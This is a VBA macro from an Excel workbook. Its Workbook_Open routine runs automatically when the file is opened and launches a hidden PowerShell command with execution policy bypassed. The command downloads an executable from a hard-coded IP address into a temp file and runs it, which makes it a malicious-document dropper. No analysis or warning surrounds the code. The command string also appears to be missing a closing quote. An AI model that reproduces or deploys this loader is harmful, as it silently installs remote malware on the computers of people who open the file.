Attribute VB_Name = "ThisWorkbook"
Attribute VB_Base = "0{00020819-0000-0000-C000-000000000046}"
Attribute VB_GlobalNameSpace = False
Attribute VB_Creatable = False
Attribute VB_PredeclaredId = True
Attribute VB_Exposed = False
Attribute VB_TemplateDerived = False
Attribute VB_Customizable = True
Private Sub Workbook_Open()
Dim sCommand As String, sOutput As String


Dim oWshShell As Object, oWshShellExec As Object
sCommand = "powershell -WindowStyle hidden -executionpolicy bypass; $TempFile = [IO.Path]::GetTempFileName() | Rename-Item -NewName { $_ -replace 'tmp$', 'exe' } –PassThru; Invoke-WebRequest -Uri ""http://3.65.2.139/read/Otblasbjyd.exe"" -OutFile $TempFile; Start-Process $TempFile;
Debug.Print sCommand
Set oWshShell = CreateObject("WScript.Shell")
Set oWshShellExec = oWshShell.Exec(sCommand)
sOutput = oWshShellExec.StdOut.ReadAll
'MsgBox (sOutput)
Set oWshShellExec = Nothing
Set oWshShell = Nothing
End Sub
